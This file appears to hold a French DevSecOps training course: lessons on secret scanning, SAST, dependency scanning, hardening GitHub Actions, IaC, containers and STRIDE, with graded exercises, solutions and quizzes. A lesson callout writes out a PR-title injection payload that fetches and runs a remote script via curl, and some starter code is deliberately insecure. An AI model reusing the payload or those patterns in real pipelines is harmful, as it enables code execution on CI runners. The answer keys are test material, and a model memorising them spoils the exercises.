window.COURSES = window.COURSES || {};
window.COURSES.devsecops = {
  id: "devsecops",
  title: "DevSecOps",
  glyph: "DS",
  hours: 9,
  certTitle: "Ingénieur DevSecOps (sécurité de la chaîne CI/CD)",
  tagline: "Intégrer la sécurité à chaque étape du cycle de livraison : code, dépendances, pipeline, IaC, conteneurs, production.",
  desc: "Culture shift-left, détection de secrets, SAST, analyse des dépendances et SBOM, sécurisation de la chaîne d'approvisionnement (signature, SLSA), durcissement des pipelines GitHub Actions, scan de l'Infrastructure as Code (Terraform, Ansible), conteneurs et Kubernetes, DAST, gestion des secrets et modélisation des menaces.",
  tags: ["shift-left", "SAST", "SCA", "SBOM", "gitleaks", "Trivy", "Checkov", "OIDC", "cosign"],
  lessons: [
    /* ------------------------------------------------------------------ */
    {
      id: "l1", part: "Fondations", title: "Pourquoi DevSecOps", duration: 20,
      summary: "Shift-left, responsabilité partagée, où placer les contrôles dans le cycle de livraison.",
      objectives: ["Expliquer le principe du shift-left", "Situer chaque famille d'outil dans le pipeline", "Comprendre pourquoi la sécurité doit être automatisée"],
      blocks: [
        { t: "h2", text: "Le problème" },
        { t: "p", html: "Une équipe qui livre dix fois par jour ne peut pas attendre un audit de sécurité trimestriel. Si la sécurité reste une porte en fin de chaîne, elle devient soit un goulet d'étranglement, soit une formalité contournée. <strong>DevSecOps</strong> consiste à intégrer les contrôles de sécurité <strong>dans</strong> le flux de livraison, de façon automatique, rapide et visible par les développeurs." },
        { t: "h2", text: "Shift-left" },
        { t: "p", html: "Plus un défaut est détecté tôt, moins il coûte. Un secret repéré par un hook <code>pre-commit</code> se corrige en dix secondes ; le même secret découvert en production impose une rotation, une analyse d'impact et parfois une déclaration d'incident." },
        { t: "table", head: ["Étape", "Contrôle typique", "Outils"], rows: [
          ["Conception", "Modélisation des menaces", "STRIDE, OWASP Threat Dragon"],
          ["Poste développeur", "Secrets, lint, SAST rapide", "pre-commit, gitleaks, Semgrep"],
          ["Pull request", "SAST, SCA, scan IaC, revue", "CodeQL, Trivy, Checkov, Dependabot"],
          ["Build", "SBOM, scan d'image, signature", "Syft, Trivy, cosign"],
          ["Préproduction", "Tests dynamiques", "OWASP ZAP"],
          ["Production", "Détection, durcissement, correctifs", "Falco, Defender, SIEM"],
        ] },
        { t: "callout", kind: "pro", title: "Responsabilité partagée", html: "L'équipe sécurité fournit les règles, les outils et l'accompagnement (« paved road ») ; l'équipe produit corrige ses vulnérabilités. Un bon indicateur : le développeur voit le résultat du scan <strong>dans sa pull request</strong>, pas dans un rapport PDF trois semaines plus tard." },
        { t: "callout", kind: "warn", title: "Le piège du bruit", html: "Activer tous les scanners en mode bloquant le premier jour produit des centaines d'alertes et une équipe qui apprend à les ignorer. On commence en mode <em>informatif</em>, on traite l'existant, puis on bloque uniquement sur les nouveaux défauts critiques." },
        { t: "classify", task: "À quelle étape ce contrôle apporte-t-il le plus de valeur ?", buckets: ["Avant le merge", "Après le déploiement"], items: [
          { t: "Détecter une clé AWS dans un fichier de configuration", b: 0 },
          { t: "Repérer un conteneur qui lance un shell inattendu", b: 1, why: "Comportement à l'exécution : détection runtime (Falco, EDR)." },
          { t: "Bloquer une dépendance avec une CVE critique connue", b: 0 },
          { t: "Vérifier qu'un bucket Terraform n'est pas public", b: 0, why: "Scan IaC sur la pull request, avant que la ressource n'existe." },
          { t: "Alerter sur une connexion admin depuis un pays inhabituel", b: 1 },
        ] },
        { t: "quiz", q: "Quelle affirmation décrit le mieux DevSecOps ?", options: ["Une équipe sécurité qui valide chaque mise en production", "Des contrôles de sécurité automatisés, intégrés au pipeline, dont les résultats sont traités par les équipes qui livrent", "Un outil unique qui scanne tout", "Un audit annuel plus fréquent"], answer: 1, explain: "C'est une pratique et une organisation, pas un produit." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l2", part: "Fondations", title: "Secrets et hooks pre-commit", duration: 25,
      summary: "Empêcher les secrets d'arriver dans Git, et réagir quand c'est déjà fait.",
      objectives: ["Installer un hook pre-commit avec gitleaks", "Scanner l'historique d'un dépôt", "Appliquer la bonne réaction à une fuite"],
      blocks: [
        { t: "h2", text: "Pourquoi c'est critique" },
        { t: "p", html: "Des robots parcourent GitHub en continu et exploitent une clé cloud publiée en quelques minutes. Et supprimer le fichier dans un nouveau commit ne sert à rien : le secret reste dans l'<strong>historique</strong>." },
        { t: "h2", text: "Le framework pre-commit" },
        { t: "code", lang: "yaml", title: ".pre-commit-config.yaml", code: `
repos:
  - repo: https://github.com/gitleaks/gitleaks
    rev: v8.21.2
    hooks:
      - id: gitleaks
  - repo: https://github.com/antonbabenko/pre-commit-terraform
    rev: v1.96.2
    hooks:
      - id: terraform_fmt
      - id: terraform_validate
` },
        { t: "term", ps: "dev@laptop:~/app$", task: "Mets en place les hooks et vérifie l'historique du dépôt.", steps: [
          { ask: "Installe les hooks Git décrits dans <code>.pre-commit-config.yaml</code>.", accept: [/^pre-commit\s+install\s*$/], hint: "<code>pre-commit install</code>", solution: "pre-commit install",
            output: `pre-commit installed at .git/hooks/pre-commit` },
          { ask: "Exécute tous les hooks sur l'ensemble des fichiers existants.", accept: [/^pre-commit\s+run\s+(--all-files|-a)\s*$/], hint: "Option <code>--all-files</code>.", solution: "pre-commit run --all-files",
            output: `Detect hardcoded secrets.................................................<span class="err">Failed</span>
- hook id: gitleaks
Finding:     aws_secret_access_key = "wJalrXUtnFEMI/K7MDENG/bPxRfiCY..."
File:        config/settings.ini
Line:        12
terraform_fmt............................................................<span class="okc">Passed</span>` },
          { ask: "Scanne maintenant tout l'historique Git avec gitleaks.", accept: [/^gitleaks\s+(git|detect)(\s+.*)?$/], hint: "<code>gitleaks git</code> (ou <code>gitleaks detect</code> en v8 ancienne).", solution: "gitleaks git -v",
            output: `    ○
    │╲
    │ ○
    ○ ░
    ░    gitleaks

Finding:     password: "Pr0d-S3cret!"
File:        ansible/group_vars/prod.yml
Commit:      9f3c2a1
Author:      ancien-stagiaire
Date:        2025-02-11
<span class="err">WRN leaks found: 2</span>` },
        ], explain: "Deux fuites : une dans l'arbre courant, une dans l'historique." },
        { t: "h2", text: "Réagir à une fuite" },
        { t: "order", task: "Remets dans l'ordre la réaction à un secret poussé sur un dépôt.", items: [
          "Révoquer ou faire tourner le secret immédiatement",
          "Vérifier dans les journaux s'il a été utilisé",
          "Remplacer le secret dans le code par une référence (coffre, variable de pipeline)",
          "Réécrire l'historique si nécessaire (git filter-repo) et prévenir l'équipe",
          "Ajouter un contrôle (pre-commit + scan en CI) pour éviter la récidive",
        ], explain: "La rotation passe <strong>avant</strong> le nettoyage de Git : le secret doit être considéré comme compromis dès qu'il a été poussé." },
        { t: "callout", kind: "tip", title: "Défense en profondeur", html: "Le hook local peut être contourné (<code>git commit --no-verify</code>). On ajoute donc le même scan en CI et, côté GitHub, la <em>push protection</em> du secret scanning qui refuse le push." },
        { t: "quiz", q: "Un développeur a poussé un mot de passe de base de données puis l'a supprimé dans le commit suivant. Que faut-il faire en priorité ?", options: ["Rien, il n'est plus dans le code", "Changer le mot de passe", "Supprimer le dépôt", "Faire un git revert"], answer: 1, explain: "Il est toujours dans l'historique et a peut-être été cloné. Tout secret exposé est compromis." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l3", part: "Analyser le code", title: "SAST : analyser le code source", duration: 25,
      summary: "Semgrep et CodeQL, règles personnalisées, gestion des faux positifs.",
      objectives: ["Distinguer SAST, SCA et DAST", "Lancer Semgrep et lire ses résultats", "Écrire une règle Semgrep simple"],
      blocks: [
        { t: "h2", text: "Trois familles d'analyse" },
        { t: "table", head: ["Type", "Analyse", "Trouve", "Ne trouve pas"], rows: [
          ["<strong>SAST</strong>", "le code source, sans l'exécuter", "injection SQL, eval, crypto faible", "erreurs de configuration du serveur"],
          ["<strong>SCA</strong>", "les dépendances déclarées", "bibliothèques avec CVE, licences", "bugs dans ton propre code"],
          ["<strong>DAST</strong>", "l'application en fonctionnement", "en-têtes manquants, XSS réfléchi", "code mort, chemin non exploré"],
        ] },
        { t: "h2", text: "Semgrep en pratique" },
        { t: "term", ps: "dev@laptop:~/app$", task: "Analyse le dépôt avec les règles recommandées de Semgrep.", steps: [
          { accept: [/^semgrep\s+(scan\s+)?--config[= ](auto|p\/default)(\s+\.)?\s*$/, /^semgrep\s+scan\s*$/], hint: "<code>semgrep scan --config auto</code>", solution: "semgrep scan --config auto",
            output: `┌──────────────────┐
│ 2 Code Findings  │
└──────────────────┘

  app/db.py
    python.lang.security.audit.formatted-sql-query
      <span class="err">Detected possible formatted SQL query. Use parameterized queries.</span>
       14┆ cur.execute(f"SELECT * FROM users WHERE name = '{name}'")

  app/utils.py
    python.lang.security.audit.eval-detected
      <span class="err">Detected the use of eval(). This can be dangerous.</span>
       8┆ return eval(expr)` },
        ], explain: "Deux vraies vulnérabilités : injection SQL et exécution de code arbitraire." },
        { t: "h2", text: "Écrire sa propre règle" },
        { t: "p", html: "La force de Semgrep : une règle ressemble au code qu'elle cherche. <code>...</code> remplace n'importe quels arguments, <code>$X</code> est une métavariable." },
        { t: "editor", task: "Écris une règle Semgrep d'identifiant <code>no-verify-false</code>, en langage <code>python</code>, sévérité <code>ERROR</code>, qui détecte les appels <code>requests.get(..., verify=False)</code>.", lang: "yaml",
          starter: `
rules:
  - id:
`,
          checks: [
            { re: /id:\s*no-verify-false/, label: "<code>id: no-verify-false</code>" },
            { re: /languages:\s*(\[\s*python\s*\]|\n\s*-\s*python)/, label: "<code>languages: [python]</code>" },
            { re: /severity:\s*ERROR/, label: "<code>severity: ERROR</code>" },
            { re: /pattern:\s*requests\.get\(\s*\.\.\.\s*,\s*verify\s*=\s*False\s*\)/, label: "<code>pattern: requests.get(..., verify=False)</code>" },
            { re: /message:\s*\S/, label: "un <code>message</code>" },
          ],
          solution: `
rules:
  - id: no-verify-false
    languages: [python]
    severity: ERROR
    message: Vérification TLS désactivée, risque d'interception (MITM).
    pattern: requests.get(..., verify=False)
` },
        { t: "callout", kind: "pro", title: "Gérer les faux positifs", html: "Ne désactive pas une règle globalement pour un seul cas. Ignore la ligne avec un commentaire justifié (<code># nosemgrep: rule-id -- entrée validée par l'allowlist</code>), relu en pull request. Les exceptions deviennent ainsi traçables." },
        { t: "quiz", q: "Quel type d'outil détecte qu'une bibliothèque <code>log4j 2.14</code> est vulnérable ?", options: ["SAST", "SCA", "DAST", "Un linter de style"], answer: 1, explain: "C'est une vulnérabilité connue (CVE-2021-44228) dans une dépendance : rôle de l'analyse de composition logicielle." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l4", part: "Analyser le code", title: "Dépendances, SBOM et supply chain", duration: 30,
      summary: "SCA avec Trivy, Dependabot, SBOM, signature d'artefacts et niveaux SLSA.",
      objectives: ["Scanner les dépendances et prioriser les CVE", "Générer un SBOM", "Signer et vérifier une image avec cosign"],
      blocks: [
        { t: "h2", text: "Ton code, c'est surtout celui des autres" },
        { t: "p", html: "Une application moderne contient souvent plus de 80 % de code tiers. Les attaques de la chaîne d'approvisionnement (SolarWinds, xz-utils, paquets npm typosquattés) visent justement ce maillon." },
        { t: "term", ps: "dev@laptop:~/app$", task: "Analyse les dépendances du projet et génère un SBOM.", steps: [
          { ask: "Scanne le système de fichiers courant avec Trivy, uniquement les sévérités HIGH et CRITICAL.", accept: [/^trivy\s+(fs|filesystem)\s+(--severity[= ]HIGH,CRITICAL\s+\.|\.\s+--severity[= ]HIGH,CRITICAL)\s*$/, /^trivy\s+(fs|filesystem)\s+(--severity[= ]CRITICAL,HIGH\s+\.|\.\s+--severity[= ]CRITICAL,HIGH)\s*$/], hint: "<code>trivy fs --severity HIGH,CRITICAL .</code>", solution: "trivy fs --severity HIGH,CRITICAL .",
            output: `requirements.txt (pip)
Total: 2 (HIGH: 1, CRITICAL: 1)

┌──────────┬────────────────┬──────────┬───────────────────┬───────────────┐
│ Library  │ Vulnerability  │ Severity │ Installed Version │ Fixed Version │
├──────────┼────────────────┼──────────┼───────────────────┼───────────────┤
│ jinja2   │ CVE-2024-56201 │ HIGH     │ 3.1.4             │ 3.1.5         │
│ pyyaml   │ CVE-2020-14343 │ <span class="err">CRITICAL</span> │ 5.3.1             │ 5.4           │
└──────────┴────────────────┴──────────┴───────────────────┴───────────────┘` },
          { ask: "Génère un SBOM au format CycloneDX dans <code>sbom.json</code>.", accept: [/^trivy\s+(fs|filesystem)\s+.*--format[= ]cyclonedx.*$/, /^syft\s+(scan\s+)?(dir:)?\.\s+-o\s+cyclonedx-json(=sbom\.json)?(\s*>\s*sbom\.json)?\s*$/], hint: "<code>trivy fs --format cyclonedx --output sbom.json .</code> ou <code>syft . -o cyclonedx-json=sbom.json</code>", solution: "trivy fs --format cyclonedx --output sbom.json .",
            output: `<span class="okc">SBOM written to sbom.json (142 components)</span>` },
        ], explain: "Le SBOM permet de répondre en quelques minutes à « sommes-nous touchés par la prochaine log4shell ? »." },
        { t: "h2", text: "Prioriser" },
        { t: "p", html: "Le score CVSS seul ne suffit pas. On croise avec l'<strong>EPSS</strong> (probabilité d'exploitation), la présence au catalogue <strong>CISA KEV</strong> (exploitée activement) et l'atteignabilité : la fonction vulnérable est-elle appelée ?" },
        { t: "h2", text: "Mises à jour automatiques" },
        { t: "code", lang: "yaml", title: ".github/dependabot.yml", code: `
version: 2
updates:
  - package-ecosystem: pip
    directory: "/"
    schedule:
      interval: weekly
  - package-ecosystem: github-actions
    directory: "/"
    schedule:
      interval: weekly
` },
        { t: "h2", text: "Signer et prouver la provenance" },
        { t: "p", html: "<strong>cosign</strong> (projet Sigstore) signe une image sans gérer de clé longue durée : en CI, l'identité OIDC du workflow sert de preuve. Au déploiement, on vérifie que l'image a bien été produite par <em>ce</em> dépôt et <em>ce</em> workflow." },
        { t: "code", lang: "bash", title: "Signature sans clé (keyless)", code: `
cosign sign ghcr.io/acme/api@sha256:4f1c...

cosign verify ghcr.io/acme/api@sha256:4f1c... \\
  --certificate-identity-regexp 'https://github.com/acme/api/.github/workflows/release.yml@.*' \\
  --certificate-oidc-issuer https://token.actions.githubusercontent.com
` },
        { t: "callout", kind: "tip", title: "SLSA", html: "Le cadre <strong>SLSA</strong> gradue la confiance dans un build : provenance générée (niveau 1), build hébergé et provenance signée (niveau 2), build isolé et non falsifiable (niveau 3). GitHub produit des attestations avec <code>actions/attest-build-provenance</code>." },
        { t: "quiz", q: "Une CVE CVSS 9.8 et une CVE CVSS 7.5 présente au catalogue CISA KEV : laquelle traiter en premier ?", options: ["La 9.8, le score est plus élevé", "La 7.5 exploitée activement, si le composant est atteignable", "Aucune, ce sont des dépendances", "Les deux en même temps sans priorité"], answer: 1, explain: "Une vulnérabilité exploitée dans la nature est un risque concret ; le CVSS mesure une gravité théorique." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l5", part: "Sécuriser la chaîne", title: "Durcir un pipeline GitHub Actions", duration: 30,
      summary: "Permissions minimales, actions épinglées, OIDC, environnements protégés, pull_request_target.",
      objectives: ["Réduire les droits du GITHUB_TOKEN", "Épingler les actions tierces par SHA", "Remplacer les secrets longue durée par OIDC"],
      blocks: [
        { t: "h2", text: "Le pipeline est une cible" },
        { t: "p", html: "Le runner CI possède des secrets de déploiement et peut écrire en production. Compromettre le pipeline, c'est compromettre tout ce qu'il déploie. L'incident <code>tj-actions/changed-files</code> (2025) a montré qu'une action tierce modifiée pouvait exfiltrer les secrets de milliers de dépôts." },
        { t: "table", head: ["Risque", "Contre-mesure"], rows: [
          ["Token trop puissant", "<code>permissions:</code> minimal au niveau du workflow"],
          ["Action tierce modifiée", "épingler par SHA complet, Dependabot pour les mises à jour"],
          ["Secret cloud longue durée", "fédération OIDC, jeton éphémère par job"],
          ["Code d'une PR externe exécuté avec secrets", "éviter <code>pull_request_target</code> + checkout du code de la PR"],
          ["Injection via titre de PR / nom de branche", "passer <code>${{ github.event... }}</code> par variable d'environnement"],
          ["Déploiement sans contrôle", "<code>environment</code> avec reviewers obligatoires"],
        ] },
        { t: "editor", task: "Durcis ce workflow : permissions globales en lecture seule (<code>contents: read</code>), <code>id-token: write</code> uniquement sur le job <code>deploy</code>, environnement <code>production</code>, et l'action <code>azure/login</code> épinglée par un SHA de 40 caractères.", lang: "yaml",
          starter: `
name: deploy
on:
  push:
    branches: [main]

jobs:
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: azure/login@v2
        with:
          creds: \${{ secrets.AZURE_CREDENTIALS }}
      - run: ./deploy.sh
`,
          checks: [
            { re: /^permissions:\s*\n\s+contents:\s*read/m, label: "<code>permissions: contents: read</code> au niveau du workflow" },
            { re: /deploy:[\s\S]*permissions:[\s\S]*id-token:\s*write/, label: "<code>id-token: write</code> sur le job deploy" },
            { re: /environment:\s*(production|\n\s+name:\s*production)/, label: "<code>environment: production</code>" },
            { re: /azure\/login@[0-9a-f]{40}/, label: "<code>azure/login</code> épinglé par SHA" },
            { re: /secrets\.AZURE_CREDENTIALS/, not: true, label: "plus de secret <code>AZURE_CREDENTIALS</code> (OIDC)" },
          ],
          solution: `
name: deploy
on:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      contents: read
      id-token: write
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: azure/login@a457da9ea143d694b1b9c7c869ebb04ebe844ef5 # v2.3.0
        with:
          client-id: \${{ vars.AZURE_CLIENT_ID }}
          tenant-id: \${{ vars.AZURE_TENANT_ID }}
          subscription-id: \${{ vars.AZURE_SUBSCRIPTION_ID }}
      - run: ./deploy.sh
` },
        { t: "callout", kind: "danger", title: "Injection de script", html: "<code>run: echo \"${{ github.event.pull_request.title }}\"</code> est vulnérable : un titre de PR contenant <code>\"; curl evil.sh | sh; \"</code> sera exécuté. Passe la valeur par <code>env:</code> et utilise <code>\"$TITLE\"</code>. L'outil <strong>zizmor</strong> détecte ces erreurs automatiquement." },
        { t: "quiz", q: "Pourquoi épingler <code>uses: org/action@&lt;sha&gt;</code> plutôt que <code>@v3</code> ?", options: ["C'est plus rapide", "Un tag peut être déplacé vers un code malveillant ; un SHA de commit est immuable", "GitHub l'impose", "Pour réduire la taille du runner"], answer: 1, explain: "Ajoute le tag en commentaire pour la lisibilité ; Dependabot sait mettre à jour les SHA." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l6", part: "Sécuriser la chaîne", title: "Scanner l'Infrastructure as Code", duration: 30,
      summary: "Checkov, Trivy config, policy as code avec OPA/Conftest, ansible-lint.",
      objectives: ["Détecter les mauvaises configurations Terraform avant l'apply", "Écrire une politique Rego simple", "Gérer les exceptions proprement"],
      blocks: [
        { t: "h2", text: "Une erreur de configuration se déploie à l'échelle" },
        { t: "p", html: "Avec l'IaC, une mauvaise configuration n'est plus une erreur ponctuelle : elle est copiée dans chaque environnement. Mais c'est aussi une chance, car le code peut être analysé <strong>avant</strong> que la ressource n'existe." },
        { t: "term", ps: "dev@laptop:~/infra$", task: "Analyse le code Terraform.", steps: [
          { ask: "Lance Checkov sur le répertoire courant.", accept: [/^checkov\s+(-d|--directory)\s+\.\s*$/], hint: "<code>checkov -d .</code>", solution: "checkov -d .",
            output: `terraform scan results:

Passed checks: 14, <span class="err">Failed checks: 3</span>, Skipped checks: 0

Check: CKV_AZURE_35: "Ensure default network access rule for Storage Accounts is set to deny"
	<span class="err">FAILED</span> for resource: azurerm_storage_account.logs
	File: /storage.tf:1-12
Check: CKV_AZURE_59: "Ensure that Storage accounts disallow public access"
	<span class="err">FAILED</span> for resource: azurerm_storage_account.logs
Check: CKV_AZURE_10: "Ensure that SSH access is restricted from the internet"
	<span class="err">FAILED</span> for resource: azurerm_network_security_rule.ssh` },
          { ask: "Vérifie aussi avec Trivy en mode configuration.", accept: [/^trivy\s+(config|conf)\s+\.\s*$/], hint: "<code>trivy config .</code>", solution: "trivy config .",
            output: `storage.tf (terraform)
Tests: 22 (SUCCESSES: 19, FAILURES: 3)
<span class="err">CRITICAL: Security rule allows ingress from public internet (0.0.0.0/0) on port 22</span>` },
        ], explain: "Deux outils, des bases de règles différentes : beaucoup d'équipes en combinent deux." },
        { t: "h2", text: "Exceptions justifiées" },
        { t: "code", lang: "hcl", title: "storage.tf", code: `
resource "azurerm_storage_account" "web" {
  #checkov:skip=CKV_AZURE_59:Site statique public, validé par RSSI (ticket SEC-142)
  name                          = "stwebprod"
  public_network_access_enabled = true
  min_tls_version               = "TLS1_2"
}
` },
        { t: "h2", text: "Policy as code avec OPA" },
        { t: "p", html: "Pour les règles propres à l'entreprise (tags obligatoires, régions autorisées), on écrit des politiques en <strong>Rego</strong> et on les applique au plan JSON avec <code>conftest</code>." },
        { t: "editor", task: "Complète la politique : refuser (<code>deny</code>) toute ressource du plan dont <code>change.after.location</code> n'est pas <code>\"francecentral\"</code>.", lang: "text",
          starter: `
package main

import rego.v1

deny contains msg if {
  rc := input.resource_changes[_]

}
`,
          checks: [
            { re: /rc\.change\.after\.location\s*!=\s*"francecentral"/, label: "condition sur <code>rc.change.after.location != \"francecentral\"</code>" },
            { re: /msg\s*:=\s*\S/, label: "un message <code>msg := …</code>" },
          ],
          solution: `
package main

import rego.v1

deny contains msg if {
  rc := input.resource_changes[_]
  rc.change.after.location != "francecentral"
  msg := sprintf("%s : région %s interdite", [rc.address, rc.change.after.location])
}
`, explain: "Usage : <code>terraform show -json tfplan > plan.json && conftest test plan.json</code>." },
        { t: "callout", kind: "tip", title: "Et Ansible ?", html: "<code>ansible-lint</code> avec le profil <code>production</code> signale les modules <code>shell</code> évitables, les permissions de fichiers manquantes ou les mots de passe en clair. Les secrets vont dans <code>ansible-vault</code> ou un coffre externe." },
        { t: "quiz", q: "À quel moment le scan IaC doit-il bloquer ?", options: ["Après l'apply en production", "Sur la pull request, avant le merge et l'apply", "Une fois par mois", "Jamais, c'est informatif"], answer: 1, explain: "C'est tout l'intérêt : corriger le code avant que la ressource vulnérable n'existe." },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l7", part: "Livrer et exploiter", title: "Conteneurs et Kubernetes", duration: 30,
      summary: "Dockerfile durci, scan d'image, Pod Security Standards, détection runtime.",
      objectives: ["Écrire un Dockerfile sans root ni outils superflus", "Scanner une image avant publication", "Appliquer un securityContext restrictif"],
      blocks: [
        { t: "h2", text: "Un Dockerfile durci" },
        { t: "editor", task: "Corrige ce Dockerfile : image de base épinglée (<code>python:3.12-slim</code>), build multi-étapes (au moins deux <code>FROM</code>), utilisateur non root (<code>USER</code> autre que root), et pas de <code>ADD</code> d'URL distante.", lang: "text",
          starter: `
FROM python:latest
ADD https://example.com/tool.sh /usr/local/bin/tool.sh
COPY . /app
RUN pip install -r /app/requirements.txt
CMD ["python", "/app/main.py"]
`,
          checks: [
            { re: /FROM\s+python:latest/, not: true, label: "pas de tag <code>latest</code>" },
            { re: /FROM\s+python:3\.12-slim/, label: "base <code>python:3.12-slim</code>" },
            { re: /FROM[\s\S]+FROM/, label: "build multi-étapes" },
            { re: /^USER\s+(?!root\b|0\b)\S+/m, label: "<code>USER</code> non root" },
            { re: /ADD\s+https?:/, not: true, label: "pas de <code>ADD</code> d'URL" },
          ],
          solution: `
FROM python:3.12-slim AS build
WORKDIR /app
COPY requirements.txt .
RUN pip install --no-cache-dir --prefix=/install -r requirements.txt

FROM python:3.12-slim
RUN useradd --uid 10001 --no-create-home app
COPY --from=build /install /usr/local
COPY --chown=app:app src/ /app/
USER 10001
CMD ["python", "/app/main.py"]
` },
        { t: "term", ps: "dev@laptop:~/app$", task: "Construis l'image puis scanne-la avant de la publier.", steps: [
          { ask: "Scanne l'image <code>acme/api:1.4.0</code> avec Trivy et fais échouer la commande (code 1) s'il y a une vulnérabilité CRITICAL.", accept: [/^trivy\s+image\s+(?=.*--exit-code[= ]1)(?=.*--severity[= ]CRITICAL).*acme\/api:1\.4\.0.*$/], hint: "<code>trivy image --exit-code 1 --severity CRITICAL acme/api:1.4.0</code>", solution: "trivy image --exit-code 1 --severity CRITICAL acme/api:1.4.0",
            output: `acme/api:1.4.0 (debian 12.8)
Total: 0 (CRITICAL: 0)

Python (python-pkg)
Total: 0 (CRITICAL: 0)
<span class="okc">exit code 0 — image publiable</span>` },
        ], explain: "<code>--exit-code 1</code> transforme le scan en porte de qualité dans le pipeline." },
        { t: "h2", text: "Côté Kubernetes" },
        { t: "code", lang: "yaml", title: "deployment.yaml (extrait)", code: `
securityContext:
  runAsNonRoot: true
  seccompProfile:
    type: RuntimeDefault
containers:
  - name: api
    image: ghcr.io/acme/api@sha256:4f1c...
    securityContext:
      allowPrivilegeEscalation: false
      readOnlyRootFilesystem: true
      capabilities:
        drop: ["ALL"]
` },
        { t: "p", html: "On impose ces règles au niveau du namespace avec les <strong>Pod Security Standards</strong> (label <code>pod-security.kubernetes.io/enforce: restricted</code>), et on vérifie les signatures d'images à l'admission (Kyverno, policy-controller de Sigstore)." },
        { t: "classify", task: "Ce réglage améliore-t-il la sécurité du conteneur ?", buckets: ["Oui", "Non"], items: [
          { t: "<code>privileged: true</code>", b: 1, why: "Donne quasiment un accès root à l'hôte." },
          { t: "<code>readOnlyRootFilesystem: true</code>", b: 0 },
          { t: "Monter <code>/var/run/docker.sock</code>", b: 1, why: "Contrôle total du moteur de conteneurs, donc de l'hôte." },
          { t: "<code>capabilities: drop: [\"ALL\"]</code>", b: 0 },
          { t: "Image référencée par digest <code>@sha256:</code>", b: 0 },
          { t: "<code>hostNetwork: true</code>", b: 1 },
        ] },
      ],
    },

    /* ------------------------------------------------------------------ */
    {
      id: "l8", part: "Livrer et exploiter", title: "DAST, secrets en production et menaces", duration: 30,
      summary: "OWASP ZAP, coffre-fort de secrets, modélisation STRIDE, indicateurs et feuille de route.",
      objectives: ["Lancer un scan DAST de base en CI", "Choisir où stocker un secret", "Conduire un atelier STRIDE léger"],
      blocks: [
        { t: "h2", text: "DAST : attaquer son application" },
        { t: "term", ps: "ci@runner:~$", task: "Lance un scan passif ZAP sur l'environnement de préproduction.", steps: [
          { accept: [/^(docker\s+run\s+.*zaproxy.*\s+)?zap-baseline\.py\s+-t\s+https:\/\/preprod\.acme\.fr\/?(\s+.*)?$/], hint: "<code>zap-baseline.py -t https://preprod.acme.fr</code>", solution: "zap-baseline.py -t https://preprod.acme.fr",
            output: `PASS: Cookie No HttpOnly Flag [10010]
PASS: Cross-Domain JavaScript Source File Inclusion [10017]
<span class="err">WARN-NEW: Content Security Policy (CSP) Header Not Set [10038] x 4</span>
<span class="err">WARN-NEW: Strict-Transport-Security Header Not Set [10035] x 4</span>
FAIL-NEW: 0	WARN-NEW: 2	INFO: 0	PASS: 56` },
        ], explain: "Le scan <em>baseline</em> est passif et rapide : idéal sur chaque déploiement en préprod. Le scan actif (<code>zap-full-scan.py</code>) se lance hors des heures de production, jamais sur la prod." },
        { t: "h2", text: "Où vivent les secrets ?" },
        { t: "table", head: ["Option", "Usage"], rows: [
          ["Identité managée / OIDC", "le meilleur : aucun secret à stocker"],
          ["Coffre (Vault, Azure Key Vault, AWS Secrets Manager)", "secrets applicatifs, rotation, audit des accès"],
          ["Secrets de pipeline", "acceptable pour la CI, à portée minimale (environnement)"],
          ["Variables d'environnement en clair dans le dépôt", "jamais"],
        ] },
        { t: "h2", text: "Modéliser les menaces avec STRIDE" },
        { t: "p", html: "Avant de coder une fonctionnalité sensible, on dessine le flux de données et on pose six questions :" },
        { t: "classify", task: "Associe chaque menace à sa catégorie STRIDE.", buckets: ["Spoofing", "Tampering", "Repudiation", "Info disclosure", "DoS", "Elevation"], items: [
          { t: "Un attaquant rejoue un jeton volé pour se faire passer pour un utilisateur", b: 0 },
          { t: "Modification du montant d'une commande dans la requête", b: 1 },
          { t: "Un admin nie avoir supprimé des données, aucun journal ne le prouve", b: 2 },
          { t: "Une page d'erreur affiche la chaîne de connexion à la base", b: 3 },
          { t: "Un upload de 10 Go sature le serveur", b: 4 },
          { t: "Un utilisateur standard accède à <code>/admin</code> en changeant l'URL", b: 5 },
        ] },
        { t: "h2", text: "Mesurer et déployer" },
        { t: "list", items: [
          "<strong>MTTR des vulnérabilités</strong> critiques (objectif typique : moins de 7 jours)",
          "<strong>Couverture</strong> : % de dépôts avec scan secrets, SAST, SCA actifs",
          "<strong>Dette</strong> : nombre de vulnérabilités ouvertes au-delà du délai",
          "<strong>Taux de faux positifs</strong> : s'il monte, les équipes décrochent",
        ] },
        { t: "order", task: "Remets dans l'ordre une feuille de route DevSecOps réaliste.", items: [
          "Inventorier les dépôts et pipelines, nommer un référent sécurité par équipe",
          "Activer détection de secrets et Dependabot partout (faible bruit, forte valeur)",
          "Durcir les pipelines : permissions minimales, OIDC, actions épinglées",
          "Ajouter SAST et scan IaC en mode informatif, traiter l'existant",
          "Passer en mode bloquant sur les nouveaux défauts critiques",
          "Signer les artefacts et vérifier les signatures au déploiement",
        ] },
        { t: "quiz", q: "Une application tourne sur une VM Azure et doit lire une base Azure SQL. Meilleure option pour l'authentification ?", options: ["Mot de passe dans appsettings.json", "Mot de passe dans une variable d'environnement", "Identité managée de la VM avec accès Entra ID à la base", "Mot de passe dans le dépôt chiffré en base64"], answer: 2, explain: "Pas de secret à stocker, à faire tourner ni à fuiter. Base64 n'est pas du chiffrement." },
      ],
    },
  ],

  /* ==================== EXAMEN ==================== */
  exam: [
    { q: "Que signifie « shift-left » ?", options: ["Déployer plus souvent", "Déplacer les contrôles de sécurité le plus tôt possible dans le cycle", "Confier la sécurité aux développeurs seuls", "Réduire le nombre d'environnements"], answer: 1, explain: "Plus tôt = moins cher à corriger." },
